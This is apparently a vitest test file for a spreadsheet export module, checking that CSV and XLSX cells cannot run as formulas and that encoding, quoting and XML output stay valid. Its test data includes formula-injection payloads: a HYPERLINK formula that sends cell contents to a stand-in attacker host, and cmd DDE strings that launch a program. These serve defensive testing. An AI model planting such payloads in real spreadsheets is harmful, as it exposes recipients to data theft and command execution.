import { describe, expect, it } from "vitest";
import JSZip from "jszip";
import { safeCsvText, toCsv, toXlsx } from "./export-file";

/** Tags open and close in order, attributes are quoted, and no bare "&" or "<" is left in text: enough to catch a broken workbook. */
function wellFormed(xmlText: string): boolean {
  const body = xmlText.replace(/^<\?xml[^>]*\?>\s*/, "");
  const stack: string[] = [];
  const tag = /<(\/?)([A-Za-z][\w:-]*)((?:\s+[\w:-]+="[^"<]*")*)\s*(\/?)>/g;
  let last = 0, m: RegExpExecArray | null;
  while ((m = tag.exec(body))) {
    const text = body.slice(last, m.index);
    if (/<|&(?!(amp|lt|gt|quot|apos);)/.test(text)) return false;
    last = tag.lastIndex;
    if (m[1]) { if (stack.pop() !== m[2]) return false; } else if (!m[4]) stack.push(m[2]!);
  }
  return stack.length === 0 && !/<|&(?!(amp|lt|gt|quot|apos);)/.test(body.slice(last));
}

describe("spreadsheet files: no cell can run as a formula", () => {
  const attacks = [
    `=HYPERLINK("http://evil.example/?x="&A1,"click")`, `=1+1`, `+cmd|' /C calc'!A0`, `-2+3`, `@SUM(1+1)`, `\t=1+1`, `\r=1+1`, `=cmd|' /C calc'!A0`,
    `+1+1`, `-1-1`, `@A1`,
  ];
  it("CSV: every dangerous start gets a leading apostrophe, and nothing else changes", () => {
    for (const a of attacks) expect(safeCsvText(a), JSON.stringify(a)).toBe(`'${a}`);
    for (const fine of ["Samir", "Ahmed Ben Salah", "سمير", "O'Brien", "GB-2026-000001", "1990-04-12", "a=b", "x+y", "name@example.test", " =1", "5", ""]) {
      expect(safeCsvText(fine), JSON.stringify(fine)).toBe(fine);
    }
  });
  it("a plain international phone number is kept as it is (it cannot be a formula); anything longer or odd is protected", () => {
    expect(safeCsvText("+355684451527")).toBe("+355684451527");
    expect(safeCsvText("+216 20 123 456")).toBe("'+216 20 123 456");   // spaces: not the strict form, protected rather than guessed
    expect(safeCsvText("+1234567890123456")).toBe("'+1234567890123456");
    expect(safeCsvText("+12345")).toBe("'+12345");
  });
  it("empty and missing values are empty cells; numbers are written as text digits", () => {
    expect(safeCsvText(null)).toBe("");
    expect(safeCsvText(undefined)).toBe("");
    expect(safeCsvText(7)).toBe("7");
  });

  it("CSV: UTF-8 with a byte-order mark, CRLF lines, quotes doubled, commas and line breaks quoted", () => {
    const buf = toCsv(["A", "B,C"], [["x \"y\"", "line1\nline2"], ["=2+2", "ok"]]);
    expect([...buf.subarray(0, 3)]).toEqual([0xef, 0xbb, 0xbf]);
    expect(buf.subarray(3).toString("utf8")).toBe('A,"B,C"\r\n"x ""y""","line1\nline2"\r\n\'=2+2,ok\r\n');
  });
  it("CSV: Arabic and Albanian text survives", () => {
    const text = toCsv(["name"], [["سمير بن صالح"], ["Çelik Ëndërr"]]).subarray(3).toString("utf8");
    expect(text).toContain("سمير بن صالح");
    expect(text).toContain("Çelik Ëndërr");
  });

  it("XLSX: a valid package whose every value is a string cell and which contains no formula at all", async () => {
    const buf = await toXlsx("Candidates", ["Name", "Phone"], [[`=HYPERLINK("http://evil.example")`, "+355684451527"], ["سمير", "<b>&\"'"], ["", null]]);
    const zip = await JSZip.loadAsync(buf);
    expect(Object.keys(zip.files).sort()).toEqual(["[Content_Types].xml", "_rels/.rels", "xl/_rels/workbook.xml.rels", "xl/styles.xml", "xl/workbook.xml", "xl/worksheets/sheet1.xml"]);
    const sheet = await zip.file("xl/worksheets/sheet1.xml")!.async("string");
    expect(sheet).not.toMatch(/<f[ >]/);                                         // no formula element anywhere
    expect(sheet).toContain(`t="inlineStr"`);
    expect(sheet).toContain("&lt;b&gt;&amp;&quot;'");                            // markup in a value is text
    expect(sheet).toContain("=HYPERLINK(");                                      // kept as visible text, harmless as a string cell
    expect(sheet).toContain("سمير");
    expect(wellFormed("<a><b></a>")).toBe(false);                               // the checker itself rejects broken XML
    expect(wellFormed("<a>x & y</a>")).toBe(false);
    expect(sheet).toContain(`<pane ySplit="1"`);                                 // the header row stays visible
    expect(await zip.file("xl/workbook.xml")!.async("string")).toContain(`name="Candidates"`);
    expect(wellFormed(sheet)).toBe(true);
  });
  it("XLSX: control characters are removed (they make a workbook unreadable) and the sheet name is made safe", async () => {
    const name = "A" + String.fromCharCode(0) + "B" + String.fromCharCode(11) + "C";
    const zip = await JSZip.loadAsync(await toXlsx("Bad/Name?[1]:*" + "x".repeat(40), ["h"], [[name]]));
    const sheet = await zip.file("xl/worksheets/sheet1.xml")!.async("string");
    expect(sheet).toContain(">ABC<");
    const wb = await zip.file("xl/workbook.xml")!.async("string");
    expect(wb).toMatch(/name="[^"\\/?*\[\]:]{1,31}"/);
  });
  it("XLSX: right-to-left sheets are marked when asked", async () => {
    const rtl = await JSZip.loadAsync(await toXlsx("S", ["h"], [["v"]], true));
    expect(await rtl.file("xl/worksheets/sheet1.xml")!.async("string")).toContain(`rightToLeft="1"`);
  });
});
